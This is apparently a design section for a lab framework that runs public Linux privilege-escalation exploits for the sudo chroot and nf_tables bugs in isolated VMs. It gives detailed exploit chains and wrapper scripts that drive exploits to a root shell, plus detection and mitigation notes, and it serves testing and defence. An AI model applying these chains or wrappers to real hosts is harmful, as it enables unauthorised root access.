| 阴性对照 | 同镜像升级到 `5.15.0-101` / `6.5.0-26` / 或 `5.15.149+` | 预期 check=ineligible，EXP 退出非 0 |

靶场要点：关掉 WiFi 网卡/减少网络负载（README 明说不稳定）；内存 ≤32GiB 或按 README 调整编译常量；每次运行前快照；配置串口日志；Host-only。

#### 3.2.8 验证步骤与成功信号

1. `uname -r` = 目标窗口；`dpkg -l linux-image-$(uname -r)` 版本 < 修复；`cat /proc/sys/kernel/unprivileged_userns_clone` = 1；`lsmod | grep nf_tables` 或 `modprobe nf_tables` 可加载。
2. 若可读：确认 `CONFIG_INIT_ON_ALLOC_DEFAULT_ON` 未开（6.4+）。
3. `local_privesc_check` → `nf_tables_2024_1086` 候选 verdict 应为 **eligible**（ubuntu 22.04/5.15.0-100 时：包版本低于 5.15.0-101；config 两项已采到为真；features.unprivileged_userns=true）。
4. 跑 `local_privesc_run {"cve":"CVE-2024-1086"}`：
   - 成功信号 A：VM 串口/终端出现 `ATOMIC_LAB_PWNED CVE-2024-1086 uid=0(root)`（或 root shell `id` 输出 `uid=0(root)`）；
   - 成功信号 B：`/var/tmp/atomic-lab-CVE-2024-1086.log` 有 `root at=...`，`$PROOF` 文件属主 0、内容 `uid=0(root)`；
   - 成功信号 C（可选）：C2 在 panic 前收到 `ok` 结果；
   - 随后 VM panic/重启 → 回滚快照。
5. 阴性对照（已修内核）：EXP 不产生 root，返回非零（公开 EXP 对此会报失败）；Agent 返回 `ERR_HARNESS_FAILED`，`exit_code:3`；门控 ineligible。

#### 3.2.9 检测与缓解

- 检测：`dmesg` 中 nf_tables 相关 KASAN/UAF/GPF、`kernel BUG`；非特权 userns 创建（`unshare(CLONE_NEWUSER)`）审计；nftables netlink 操作来自非特权用户；`/proc/sys/kernel/modprobe` 被改写（`modprobe_path` 篡改检测）；`/sbin/modprobe` 完整性；已知 EXP 二进制特征与内存中的编译常量；CISA KEV。
- 缓解：升级内核（上游 5.15.149 / 6.1.76 / 6.6.15；发行版 USN-6686-1 等）；禁非特权 userns（`sysctl -w kernel.unprivileged_userns_clone=0`、`user.max_user_namespaces=0`；Ubuntu 24.04 起默认由 AppArmor 限制）；容器侧 seccomp 禁 `unshare`/`clone(CLONE_NEWUSER)`、不授予 `CAP_NET_ADMIN` 于 userns；`CONFIG_INIT_ON_ALLOC_DEFAULT_ON=y` 作为纵深（非万能）。

---

### 3.3 CVE-2025-32463 — sudo `-R/--chroot` NSS 劫持（并核实与 CVE-2025-32462 的区别）

#### 3.3.1 组件与根因（两条 CVE 是两回事）

**CVE-2025-32463（本条目，`--chroot`）**

- 组件：sudo 的 `-R/--chroot` 选项（1.9.14 引入的路径解析变更）。
- 根因（sudo.ws 公告）：1.9.14 修改了路径解析逻辑，在 sudoers 仍在评估阶段就经 `chroot()` 使用用户指定的根目录；攻击者在用户可控的 chroot 目录里放一个 `/etc/nsswitch.conf`，就能诱导 sudo 加载任意共享库（NSS 模块）→ 以 root 执行代码，即使命令并未列在 sudoers 中，也能借由 chroot 内解析把"可执行的东西"换掉。修复方式：**1.9.17p1 直接回退该变更，并把 chroot 特性标记为已弃用、将移除**。
- 前提要点：`-R` 只有在 sudoers 的匹配规则**允许**时才被接受（`sudoers(5)` 的 `Chroot_Spec`：`CHROOT=目录`，或特殊值 `CHROOT=*` 表示用户可用 `-R` 自行指定根目录；`runchroot` 默认值亦可）。上游公告措辞为 "if the sudoers file allows it"。公开 PoC 的环境描述不一（有的称在 sudoers 检查前触发、无需 sudo 权限；有的明确要求规则含 `CHROOT=`/`runchroot`）——**以靶场实测的策略门为准**（§3.3.8）。

**CVE-2025-32462（不是本 P0，但必须区分清楚）**

| 维度 | CVE-2025-32463 | CVE-2025-32462 |
|---|---|---|
| 选项 | `-R` / `--chroot` | `-h` / `--host` |
| 缺陷 | chroot 内路径解析导致加载攻击者 NSS 库 | `--host` 本应只与 `-l/--list` 联用，却可作用于执行/编辑命令；主机字段被"用户自选主机"绕过 |
| 受影响版本 | **1.9.14 – 1.9.17（含）** | **1.8.8 – 1.9.17（含）**（范围更宽） |
| 前提 | sudoers 规则允许 `-R`（`CHROOT=`/`runchroot`，待靶场确认） | sudoers 中存在**主机字段既非当前主机也非 `ALL`** 的规则，且用户被列出（如 `alice cerebus = ALL`）；典型于多机共用 sudoers / LDAP sudoers |
| 修复 | 1.9.17p1（回退 chroot 特性） | 1.9.17p1（限制 `--host` 只用于列表） |
| 报告者/批次 | Rich Mirch（Stratascale CRU）；同批 USN-7604-1 | 同左；同一批修复 |
| 类型 | userland LPE | userland LPE |

- 结论：底稿把 32462 写成"sudo < 1.9.17p1"不够准确——上游公告写明 **1.8.8 起**；且它与 32463 的根因、选项、前提完全不同，不能合并为一条。建议 P1 单列（见 §4 简表备注），本次不为其建 harness（利用面完全依赖 sudoers 主机字段写法，且公开 EXP 稀少）。

#### 3.3.2 受影响版本（32463）

| 范围 | 版本 | 证据 |
|---|---|---|
| 上游受影响 | `1.9.14` – `1.9.17`（含） | sudo.ws `chroot_bug` 公告（一级） |
| 上游修复 | `1.9.17p1`（回退并弃用 `--chroot`） | 同上 |
| 不受影响 | `< 1.9.14`（无该特性变更）；`1.9.17p1+` | 同上 |
| 发行版（仓库已有） | Ubuntu 24.04 修于 `1.9.15p5-3ubuntu5.24.04.1`（USN-7604-1）；24.10/25.04 同批；22.04 及更早不受影响（sudo 1.9.5p2 系列） | `catalog.go:266–268`；底稿 §4.1 |

#### 3.3.3 利用前提

- 本地用户；存在**受影响的 sudo 1.9.14–1.9.17**；sudoers 中存在允许 `-R` 的规则（`CHROOT=<dir>` 或 `CHROOT=*`，或 `runchroot` 默认；具体以 `sudo -l`/`sudo -nR` 实测）。
- 文件系统可创建目录与写 `etc/nsswitch.conf`、放恶意 NSS `.so`（用户家目录/tmp 可写即可）；需要 glibc NSS（/etc/nsswitch.conf 存在的系统）。
- 不需要密码的规则（NOPASSWD）**或** 已缓存凭据：harness 无 TTY，sudo 口令提示会直接失败。**注意不要用 `NOPASSWD: ALL` 造靶场**——那本身就是 root，违背"提权"语义；应用 `NOPASSWD: CHROOT=* /usr/bin/id` 这类只允许无害命令的规则（语法以 `sudoers(5)` 1.9.14+ 为准，`visudo -c` 校验）。
- 架构无关（PoC 是脚本/本地库）；仓库现有 Entry `Arch: ["amd64"]` 可放宽为 `["amd64","arm64"]`。

#### 3.3.4 公开 PoC / EXP 与成熟度

| 来源 | 类型 | 说明 |
|---|---|---|
| [sudo.ws advisory: Local Privilege Escalation via chroot option](https://www.sudo.ws/security/advisories/chroot_bug/) | 一级公告 | 版本、根因、修复（回退） |
| [Stratascale advisory（CVE-2025-32463）](https://www.stratascale.com/vulnerability-alert-CVE-2025-32463-sudo-chroot) | 研究披露 | 原始报告者分析（站点现重定向，按公告引用） |
| `pr0v3rbs/CVE-2025-32463_chwoot`（`sudo-chwoot.sh`） | 公开 PoC（shell，构建伪 chroot + NSS 库 → root shell） | 被多方引用，Metasploit 模块参考其思路 |
| `K1tt3h/CVE-2025-32463-POC`、`0xdak/CVE-2025-32463_exploit`（Rust）、`0p5cur/CVE-2025-32463-POC` | 多个复现 | 说明公开成熟度 |
| Metasploit `exploit/linux/local/sudo_chroot_cve_2025_32463` | 框架模块 | 成熟度佐证 |
| Exploit-DB 52352（"Sudo chroot 1.9.17 Local Privilege Escalation"） | 公开 EXP | — |

- 成熟度：**高**（2025-06-30 披露，随即可复现）。类型：**本地提权**（userland）。

#### 3.3.5 利用链与副作用

- 链：创建用户可控目录作为伪根（含 `etc/nsswitch.conf` 与恶意 `libnss_*.so`）→ `sudo -R <伪根> <命令>` → sudo 在策略评估阶段按伪根解析用户/组 → 以 root 加载攻击者 NSS 库 → 构造函数执行 → 以 root 运行任意代码。部分 PoC 用不存在的命令名，仅触发用户名解析。
- **panic**：不会（纯用户态动态加载）。
- **需重试**：基本不需要；失败点通常是策略拒绝（`-R` 不被允许）或 sudo 口令交互。
- **文件系统**：在临时目录创建伪根与 NSS 库（PoC 自己清理）；sudoers 不被修改。无需重启。
- 与 32462 的区别决定了副作用也不同：32462 不发散到文件系统，只是"用错主机规则跑命令"，但要求特定 sudoers 写法。

#### 3.3.6 Atomic-Lab 接入

**(a) catalog**：Entry 已存在（`catalog.go:250–271`），字段复核：

- `PackageMin "1.9.14"`、`PackageFixed ["1.9.17p1"]`（单调）→ 对 `1.9.15p5`、`1.9.17` 均判"低于修复"→ 正确；`1.9.17p1+`、`1.9.18+` → ineligible；`1.9.13` → 低于 min → ineligible。**该条目的包窗口无需改**。
- `RequiredFeatures: ["sudoers_allows_chroot"]` —— **当前 `probeFeatures()` 从不写这个键**（`currenthost_linux.go:209–220` 只有 5 个固定键 + 1 个条件键）→ 永远 unknown → 该条目永远不可能 eligible。需要新增特征探测（§2.2）。
- `Arch: ["amd64"]`：建议改 `["amd64","arm64"]`（脚本型 PoC，架构无关）。
- `TestedDistros: ["ubuntu 24.04"]`、`DistroFixes` 已填 → Ubuntu 24.04 上包版本低于 `1.9.15p5-3ubuntu5.24.04.1` 时通过测试行；但 features 缺失仍 unknown。
- `SideEffects` 已写"创建临时 chroot 目录…无内核修改"，准确；可补一句"需要 sudoers 规则允许 -R，且 harness 需要无口令规则或已缓存凭据（无 TTY）"。
- `supportFor("CVE-2025-32463")` 增加说明（外部 wrapper）。

**(b) 门控需要的主机事实**

| 事实 | 现状 | 需新增 |
|---|---|---|
| sudo 包版本 | ✅ | — |
| `sudoers_allows_chroot` | ❌ | best-effort 读 `/etc/sudoers`、`/etc/sudoers.d/*` 扫 `runchroot`、`CHROOT=`（`sudoersNegatedRootRE` 同款扫描）。非 root 读不到 → 键缺失 → unknown。**不要**为了探测而执行 `sudo -R`（那本身就是触发） |
| `sudo_passwordless`（可选） | ❌ | 可跑只读 `sudo -n -l`（2s 超时、无 shell）解析 "may run the following commands" 与 "NOPASSWD"；仅作运营提示，不做门控 |
| 发行版/版本 | ✅ | — |

**(c) harness 形态（外部 wrapper，薄）**

```sh
#!/bin/sh
# CVE-2025-32463 Atomic-Lab harness wrapper：调用运维放置的公开 PoC 脚本并验证 root 属主 marker
set -u
DIR=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
CVE="CVE-2025-32463"
NONCE="${ATOMIC_LAB_RUN_NONCE:-manual}"
PROOF="${ATOMIC_LAB_PROOF_DIR:-/tmp}/pwned-$NONCE"
rm -f "$PROOF" 2>/dev/null || true

POC="$DIR/CVE-2025-32463.d/<PUBLIC_POC>"
[ -x "$POC" ] || { echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":false,\"reason\":\"missing_public_poc\"}"; exit 2; }

# 公开 PoC 一般会自己 sudo -R 拉起 root shell；把取证命令经 stdin 喂给它
printf 'id -u > %s; id >> %s; exit\n' "$PROOF" "$PROOF" | "$POC" >/dev/null 2>&1 || true

if [ "$(stat -c %u "$PROOF" 2>/dev/null || echo -1)" = "0" ] && grep -q 'uid=0(root)' "$PROOF" 2>/dev/null; then
  echo "ATOMIC_LAB_PWNED $CVE uid=0(root)"
  echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":true,\"uid\":0,\"marker\":\"$PROOF\",\"reboot_required\":false}"
  exit 0
fi
echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":false,\"reason\":\"policy_or_poc_failure\"}"
exit 3
```

- 若公开 PoC 不接受 stdin（某些变体直接 `execve("/bin/sh")` 绑定 tty），需要选一个能非交互执行的版本；harness 没有 TTY，交互式 shell 会立刻 EOF。
- 退出码 2 的典型来源：靶场 sudoers 未放开 `-R`（策略门），不是漏洞不存在——报告里要区分。

**(d) payload**：`{"cve":"CVE-2025-32463"}`。

**(e) 预期返回**：`status=ok`、`exit_code:0`、output 含两行标记；`eligibility.verdict` 大概率为 **unknown**（`sudoers_allows_chroot` 未上报），`reasons` 会列出"required feature sudoers_allows_chroot was not reported"。这是**预期且诚实**的：门控不阻断，报告写明 "gate unknown + harness 实测成功"。

#### 3.3.7 隔离靶场镜像

| 镜像 | sudo 版本 | 说明 |
|---|---|---|
| **Ubuntu 24.04 GA（快照）** | `1.9.15p5-3ubuntu5`（修复前） | catalog 的 tested 行。sudoers 增加 `lab ALL=(root) NOPASSWD: CHROOT=* /usr/bin/id`（或按公开 PoC 需要的最小规则），`visudo -c` 校验 |
| Ubuntu 24.10 / 25.04（快照） | `1.9.17` 系列（< `1.9.17p1-...`） | 1.9.17 也在范围 |
| 自建/容器 | 从源码编 `1.9.15p5`、`1.9.16p2`、`1.9.17` | 用于验证版本边界；非 Ubuntu 的 sudoers 写法同样适用 |
| 阴性对照 A | Ubuntu 24.04 升级 sudo 到 `1.9.15p5-3ubuntu5.24.04.1` | `-R` 被拒/特性回退 → 失败 |
| 阴性对照 B | Ubuntu 22.04（sudo `1.9.5p2`） | 无 chroot 路径解析变更 → 失败 |
| 阴性对照 C | Ubuntu 24.04 未放 `-R` 的 sudoers（普通 `lab ALL=(root) /usr/bin/id`） | 证明策略门：应失败并退出 2 |

#### 3.3.8 验证步骤与预期成功信号

1. `sudo -V | head -1` → `1.9.15p5` 等窗口内版本；`dpkg -l sudo` 低于 `1.9.15p5-3ubuntu5.24.04.1`。
2. **策略门实测**：以 lab 用户在靶场执行 `sudo -nR /tmp <sudoers 允许的命令>`（只读、无害，如 `/usr/bin/id`）：
   - 报 `sudo: you are not permitted to use the -R option with ...` → 策略门关闭 → 需要补 `CHROOT=*`；
   - 能执行 → 策略门打开，可安装 harness。
3. 快照后部署 `CVE-2025-32463` wrapper + `CVE-2025-32463.d/` PoC。
4. `local_privesc_check` → `sudo_chroot` 候选 verdict 为 `unknown`（若无读 sudoers 权限）或 `eligible`（若 Agent 以可读 sudoers 的上下文运行且命中 `CHROOT=`）。
5. `local_privesc_run {"cve":"CVE-2025-32463"}` → 期望 `ok`、`exit_code:0`、output 含 `ATOMIC_LAB_PWNED CVE-2025-32463 uid=0(root)`。
6. 阴性对照：升级 sudo / 去掉 `CHROOT=` 规则 → `ERR_HARNESS_FAILED`，`exit_code:2`（策略）或 `3`（PoC 失败）；check 在升级后变 `ineligible`。
7. 快照回滚。

#### 3.3.9 检测与缓解

- 检测：sudo 版本审计（`1.9.14–1.9.17`）；auditd 记录 `sudo -R`/`--chroot` 调用与 argv 中的用户可写目录；进程树里 sudo 子进程 dlopen 非系统路径的 `libnss_*`（`/etc/ld.so.preload`/`LD_DEBUG` 类审计，或 eBPF uprobe `dlopen`）；非特权用户目录中出现 `libnss_*.so.2` 与 `etc/nsswitch.conf`；sudoers 中出现 `CHROOT=`/`runchroot` 即高风险配置（审计项）。
- 缓解：升级 sudo ≥ 1.9.17p1（`--chroot` 已被移除/弃用）；从 sudoers 移除 `CHROOT=` 与 `runchroot`；不要对用户开放 `-R`；sudoers 最小权限；监控版本。**注意**：升级 1.9.17p1 同时修 32462；两漏洞同批 USN-7604-1。

---

### 3.4 CVE-2026-23111 — nf_tables `nft_map_catchall_activate()` 反转判断 → chain UAF

#### 3.4.1 组件与根因

- 组件：Linux 内核 netfilter nf_tables（`net/netfilter/nf_tables_api.c` 的 `nft_map_catchall_activate()`）。
- 根因（kernel.org CVE mbox 原文）：该函数在事务 abort 路径上本应重新激活被去激活的 catchall map 元素，但其"元素是否活跃"的判断写反了（与 `nft_mapelem_activate()` 相反）：跳过需要恢复的非活跃元素、反而处理已活跃元素，导致 `nft_data_hold()` 不被调用、`chain->use` 引用计数不被恢复。每个 abort 周期都会永久减一次 `chain->use`；当它降到 0，`DELCHAIN` 就能成功释放仍被 catchall verdict 引用的 chain → **UAF**。
- 重要背景：这是**回归**——`nft_map_catchall_activate()` 由 CVE-2023-4244 的修复 commit `628bd3e49cba`（"drop map element references from preparation phase"，2023-09）引入，凡取了该修复的稳定分支都继承了这一反转判断；修复 commit `f41c5d15`（2026-02-05）只删了一个 `!`。

#### 3.4.2 受影响版本

| 口径 | 内容 | 证据等级 |
|---|---|---|
| 引入 | CVE-2023-4244 修复 `628bd3e49cba`（2023-09，主线约 v6.6）；回移至当时的稳定分支：`4.19.316`、`5.4.262`、`5.10.188`、`5.15.121`、`6.1.36`、`6.3.10`、`6.4` | 高（kernel.org mbox + letsr00t 分析；逐分支 tag 中 5.4.262 经其确认） |
| 修复（上游 stable） | `5.15.200`、`6.1.163`、`6.6.124`、`6.12.70`、`6.18.10`、`6.19`（以 mbox 为准） | 高（底稿引 mbox；落地复核） |
| 未受影响 | 早于回归的基线：≤5.4 早期基线（Ubuntu 20.04 的 5.4 主线基线）、5.10 < 5.10.188、5.15 < 5.15.121、6.1 < 6.1.36 等 | 中（按分支 min 推断） |
| Ubuntu（分析仓库口径） | 22.04 `5.15.0-174.184` 修复；24.04 `6.8.0-107.107` 修复；25.10 `6.17.0-20.20` 修复；公开 EXP 点名 `6.8.0-101-generic`（仍受影响） | 中（letsr00t README 引 Ubuntu tracker） |
| Debian | `6.12.5-amd64` 受影响（letsr00t 实测目标）；`6.1.172` 亦被列为受影响目标（Knz-source 口径） | 中 |
| RHEL/Rocky | 受影响；修复公告 RLSA-2026-6570 | 中低（二级） |
| CVSS | 7.8（High） | 中高 |

#### 3.4.3 利用前提

- 本地非特权用户；`CONFIG_NF_TABLES` + `CONFIG_USER_NS`；**非特权 user+net namespace 可用**（Ubuntu 24.04 还要求 `kernel.apparmor_restrict_unprivileged_userns=0`，或运行在已 profile 化允许 userns 的进程里）。
- 公开 EXP 均 x86-64；成功还受构建配置约束：
  - `CONFIG_RANDOM_KMALLOC_CACHES` 必须关闭（开启时 `nft_chain`(136B→kmalloc-cg-192) 与 name(32B→kmalloc-cg-32) 的回收随机化到不同 cache，回收失败）；
  - `CONFIG_X86_KERNEL_IBT` 必须关闭（否则伪造 `expr->ops->eval` 的前向栈迁移落到非 `endbr64` 地址 → #CP → **内核 panic**）；
  - 依赖 per-build offsets（`nft_chain` 字段偏移 88、`single_open` 偏移、`init_task`/`task_struct`/`net` 布局、gadget、`commit_creds`/`init_cred`、KPTI trampoline）；跨内核移植需重算偏移表（读 BTF/vmlinux，运行时用 `/proc/kcore` 校验 alternatives 改写）。
- 容器内可用（kinokopio 仓库称含"container escape to the host"）；不是 VM 逃逸。

#### 3.4.4 公开 PoC / EXP 与成熟度

| 来源 | 类型 | 目标/前提 | 说明 |
|---|---|---|---|
| [kernel.org CVE-2026-23111 mbox](https://git.kernel.org/pub/scm/linux/security/vulns.git/plain/cve/published/2026/CVE-2026-23111.mbox) / [lore](https://lore.kernel.org/linux-cve-announce/2026021300-CVE-2026-23111-9762@gregkh/) | 一级公告 | 通用 | 引入/修复版本、根因 |
| [ubuntu.com/security/CVE-2026-23111](https://ubuntu.com/security/CVE-2026-23111) | 发行版公告 | Ubuntu | 修复 ABI |
| [kinokopio/CVE-2026-23111](https://github.com/kinokopio/CVE-2026-23111) | 公开 EXP | `Ubuntu 6.8.0-101-generic`，未特权用户 → **host root**，并称可容器逃逸 | 底稿称其覆盖率 6.22 后 6.8 系列 |
| [letsr00t/nft-catchall-uaf](https://github.com/letsr00t/nft-catchall-uaf)（[README](https://raw.githubusercontent.com/letsr00t/nft-catchall-uaf/master/README.md)） | 完整 EXP（`exploit.c`，自包含）+ 检测器 | Debian `6.12.5-amd64`，`ibt=off`，`RANDOM_KMALLOC_CACHES=off` | 有 `exploit check`（内核无关的**可达性**检测：DELCHAIN 被错误接受则打印 `VULNERABLE`，打补丁后 `DELCHAIN` 返回 `-EBUSY` 无输出）；完整 EXP 2–3 分钟，fresh boot 首次命中，成功后在 `/tmp/rootsh` 留 setuid-root shell；多次失败累积 RCU stall 残留 → **两次运行之间要重启**；提供 eBPF 控制面序列检测器思路 |
| [Knz-source/CVE-2026-23111-POC-noddlenpottato](https://github.com/Knz-source/CVE-2026-23111-POC-noddlenpottato) | 公开 EXP（C/Python/Rust + autopwn） | 宣称 Debian/Ubuntu/RHEL/Fedora，Linux 5.10–6.18，自动 KASLR 绕过/任意读/ROP | 证据等级中低（仓库自述）；可作第二 harness 备选 |
| [Exodus Intelligence 分析（2026-06-08）](https://blog.exodusintel.com/2026/06/08/off-by-exploiting-a-use-after-free-in-the-linux-kernel)、[FuzzingLabs 复现（trigger）](https://fuzzinglabs.com/repro-cve-2026-23111) | 研究 | — | 原始利用策略/触发器；无完整 EXP |
| [Mallory 条目](https://mallory.ai/vulnerabilities/CVE-2026-23111)、[OSV](https://osv.dev/vulnerability/CVE-2026-23111) | 聚合 | — | 版本/引用 |

- 成熟度：**高**（已有 2–3 个完整 EXP 仓库；但全部绑定具体构建/关闭缓解）。
- 类型：LPE（+ 容器逃逸）；非远程。

#### 3.4.5 典型利用链与副作用

- 链（letsr00t 版）：建 table + chain C + pipapo verdict map（catchall `* : goto C`）+ base chain 里 `goto C` 规则（`C->use=2`）→ 同批 `DELSET(map)` + 一个必然失败的操作 → abort 路径漏恢复 → `C->use` 净减 1 → 再次干净删除 map → `use=0` 但 base-chain 规则仍引用 → `DELCHAIN C` 被接受并释放 → 规则悬垂。随后：用 `nft_chain`(136B, kmalloc-cg-192) 与 name(32B, kmalloc-cg-32) 两个 size-class 的回收做 KASLR 泄漏（`seq_operations.start` = `single_open`）→ 任意读（`GETRULE` 读 `chain->name` 指向的地址）→ 泄漏 canary / `init_cred` / 被释放 chain 自身地址 → 伪造 blob/chain/expr_ops → 在 `nft_do_chain()` 里 `expr->ops->eval()` 处 RIP 控制 → ROP `commit_creds(init_cred)` + `__rcu_read_unlock` + KPTI trampoline iretq 回用户态 → 落 setuid-root shell。
- **触发上下文**：EXP 把 loopback up 后经 `LOCAL_OUT` base chain 发包，使 `nft_do_chain()` 在调用任务上下文执行（软中断上下文里的 fault 会变 panic）；因此**失败的 reclaim 通常不 panic**，但会累积 RCU stall 残留 → 建议每次运行前重启/回滚。
- **panic**：IBT 开启时伪造 eval 目标非 `endbr64` → #CP → panic；`RANDOM_KMALLOC_CACHES` 开启 → 回收失败（多为静默失败/重试）；偏移不匹配 → 可能 panic（"wrong gadget = instant kernel panic"）。`RiskOfCrash=true`、`NeedsReboot=true`。
- **耗时**：完整 EXP 约 **2–3 分钟**（大部分耗在任意读阶段：每 8 字节读都要删/重喷 reclaimer tables 并等一个 RCU grace）。**现有 60s 超时必然 `ERR_TIMEOUT`**。
- **文件系统**：在 `/tmp` 留下 setuid-root shell（需清理/快照回滚）；不改系统盘其它文件；`NeedsReboot=true`。
- **稳定性**：fresh boot 首次命中（Debian 目标）；连续多次后可能 wedged VM，需重启。

#### 3.4.6 Atomic-Lab 接入

**(a) catalog 条目（新增；依赖 §2.1 的 `KernelBranches` / `ExcludedFeatures` 或沿用 `ExcludedConfig`）**

```go
{
    ID: "CVE-2026-23111", CVE: "CVE-2026-23111",
    Name: "nf_tables nft_map_catchall_activate() inverted genmask check → chain use-after-free", Year: 2026,
    Component: "Linux kernel netfilter nf_tables", Category: "kernel-lpe",
    Affected: "Regression introduced by the CVE-2023-4244 fix 628bd3e49cba (2023-09, ~v6.6) and backported to 4.19.316/5.4.262/5.10.188/5.15.121/6.1.36/6.3.10/6.4; fixed by f41c5d15 (2026-02-05) in 5.15.200/6.1.163/6.6.124/6.12.70/6.18.10/6.19",
    Preconditions: "Local unprivileged user; CONFIG_NF_TABLES + CONFIG_USER_NS; unprivileged user+net namespaces allowed (Ubuntu 24.04: kernel.apparmor_restrict_unprivileged_userns=0); public exploits are x86-64 and require CONFIG_RANDOM_KMALLOC_CACHES=n and CONFIG_X86_KERNEL_IBT=n",
    Confidence: "medium", LocalPrivesc: true, LabOnly: true,
    Sources: []string{
        "https://git.kernel.org/pub/scm/linux/security/vulns.git/plain/cve/published/2026/CVE-2026-23111.mbox",
        "https://ubuntu.com/security/CVE-2026-23111",
        "https://github.com/kinokopio/CVE-2026-23111",
        "https://github.com/letsr00t/nft-catchall-uaf",
        "https://osv.dev/vulnerability/CVE-2026-23111",
    },
    Arch: []string{"amd64"},
    // 新增字段（§2.1）：作用于 HostInfo.KernelBase（上游基线），不是 KernelRelease
    KernelBranches: []BranchWindow{
        {Series: "4.19", Min: "4.19.316"}, // Fixed 待 mbox 复核
        {Series: "5.4", Min: "5.4.262"},
        {Series: "5.10", Min: "5.10.188"},
        {Series: "5.15", Min: "5.15.121", Fixed: "5.15.200"},
        {Series: "6.1", Min: "6.1.36", Fixed: "6.1.163"},
        {Series: "6.4", Min: "6.4"}, // 6.4.y 修复版本待复核
        {Series: "6.6", Min: "6.6", Fixed: "6.6.124"},
        {Series: "6.12", Min: "6.12", Fixed: "6.12.70"},
        {Series: "6.18", Min: "6.18", Fixed: "6.18.10"},
        {Series: "6.19", Min: "6.19"},
    },
    RequiredConfig: []string{"CONFIG_USER_NS", "CONFIG_NF_TABLES"},
    ExcludedConfig: []string{"CONFIG_X86_KERNEL_IBT", "CONFIG_RANDOM_KMALLOC_CACHES"},
    RequiredFeatures: []string{"unprivileged_userns"},
    TestedDistros:    []string{"ubuntu 22.04", "ubuntu 24.04"},
    DistroFixes: map[string][]string{
        "ubuntu 22.04": {"5.15.0-174"}, // 5.15.0-174.184
        "ubuntu 24.04": {"6.8.0-107"},  // 6.8.0-107.107
        // ubuntu 25.10: 6.17.0-20.20（如需支持另加）
    },
    SideEffects: []string{
        "public full exploit takes 2-3 minutes (per-8-byte arbitrary read waits one RCU grace period); the default 60s harness timeout will cut it off",
        "process-context trigger (LOCAL_OUT base chain): a missed reclaim usually does not panic, but failed attempts accumulate RCU-stall residue — reboot between runs",
        "on kernels with CONFIG_X86_KERNEL_IBT=y the forged eval() forward-edge pivot faults (#CP) → kernel panic; with CONFIG_RANDOM_KMALLOC_CACHES=y the kmalloc-cg-192/32 reclaim breaks",
        "public full exploit is bound to per-build offsets (Debian 6.12.5 target; Ubuntu 6.8 target separately); other builds need offset re-derivation",
        "Debian target leaves a setuid-root /tmp/rootsh and requires CONFIG_RANDOM_KMALLOC_CACHES=off; container escape to host root is reported for the Ubuntu 6.8.0-101-generic target",
    },
    Reliability: "low", RiskOfCrash: true, NeedsReboot: true,
    HarnessTimeoutSec: 300, // 新增字段：2-3 分钟 + 余量
},
```

`supportFor` 建议：`"external harness PrivescHarnessDir/CVE-2026-23111 (operator-supplied public exploit; per-build offsets; 2-3 min runtime; requires HarnessTimeoutSec>=300)"`。

**(b) 门控需要检测的主机事实（新增，全部只读）**

| 事实 | 键 | 说明 |
|---|---|---|
| 内核上游基线 | `HostInfo.KernelBase` | Ubuntu `/proc/version_signature` 尾字段；Debian 用 `linux-image-<release>` 包版本；见 §2.2 |
| userns 是否真的可用 | `Features["unprivileged_userns"]` | 修正后要纳入 `apparmor_restrict_unprivileged_userns` |
| `CONFIG_USER_NS` / `CONFIG_NF_TABLES` | `Configs` | 已有探测 |
| `CONFIG_X86_KERNEL_IBT` / `CONFIG_RANDOM_KMALLOC_CACHES` | `Configs` | 新增探测；读不到 → unknown（保守） |
| 发行版修复 ABI | `DistroFixes` | 5.15.0-174 / 6.8.0-107 等 |

**(c) harness 形态：外部 wrapper + 公开 EXP（需先实现 `HarnessTimeoutSec`）**

```sh
#!/bin/sh
# CVE-2026-23111 Atomic-Lab harness wrapper（编排 + 取证；真实 EXP 由运维放置并自担风险）
set -u
DIR=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
CVE="CVE-2026-23111"
NONCE="${ATOMIC_LAB_RUN_NONCE:-manual}"
PROOF="${ATOMIC_LAB_PROOF_DIR:-/tmp}/pwned-$NONCE"
RUNLOG="${ATOMIC_LAB_RUNLOG:-/var/tmp/atomic-lab-$CVE.log}"
rm -f "$PROOF" 2>/dev/null || true
EXP="$DIR/CVE-2026-23111.d/exploit"
[ -x "$EXP" ] || { echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":false,\"reason\":\"missing_public_poc\"}"; exit 2; }

# 0) 可选：内核无关的可达性自检（letsr00t 版提供 `check` 子命令）；返回非 VULNERABLE 直接 2
# "$EXP" check 2>/dev/null | grep -q VULNERABLE || { echo "..."; exit 2; }

# 1) 完整 EXP：内部会 fork 重试并最终落到 root shell（letsr00t 版同时落 setuid-root /tmp/rootsh）
echo "start cve=$CVE nonce=$NONCE at=$(date -u +%FT%TZ)" >> "$RUNLOG" 2>/dev/null || true
if [ -u /tmp/rootsh ]; then :; fi
# 用 stdin 喂取证命令给 EXP 拉起的 root shell；不同 EXP 的交互方式不同，按实际选用调整
printf 'id -u > %s; id >> %s; exit\n' "$PROOF" "$PROOF" | "$EXP" >/dev/null 2>&1 &
EXP_PID=$!
# 轮询等待 marker 出现（最多 240s），不阻塞于 EXP 自己是否退出
i=0
while [ $i -lt 240 ] && [ ! -f "$PROOF" ]; do sleep 1; i=$((i+1)); done
wait $EXP_PID 2>/dev/null || true

# 兜底：若 EXP 留下了 setuid-root helper（letsr00t 版 /tmp/rootsh），用它补写 marker
if [ ! -f "$PROOF" ] && [ -u /tmp/rootsh ]; then
  /tmp/rootsh -p -c "id -u > '$PROOF'; id >> '$PROOF'" >/dev/null 2>&1 || true
fi

if [ "$(stat -c %u "$PROOF" 2>/dev/null || echo -1)" = "0" ] && grep -q 'uid=0(root)' "$PROOF" 2>/dev/null; then
  echo "ATOMIC_LAB_PWNED $CVE uid=0(root)"
  echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":true,\"uid\":0,\"marker\":\"$PROOF\",\"side_effects\":[\"setuid_helper_on_disk\",\"rcu_residue_expected\"],\"reboot_required\":true,\"attempts\":1}"
  echo "root at=$(date -u +%FT%TZ)" >> "$RUNLOG" 2>/dev/null || true
  exit 0
fi
echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":false,\"reason\":\"no_root_owned_marker\",\"elapsed\":$i}"
exit 3
```

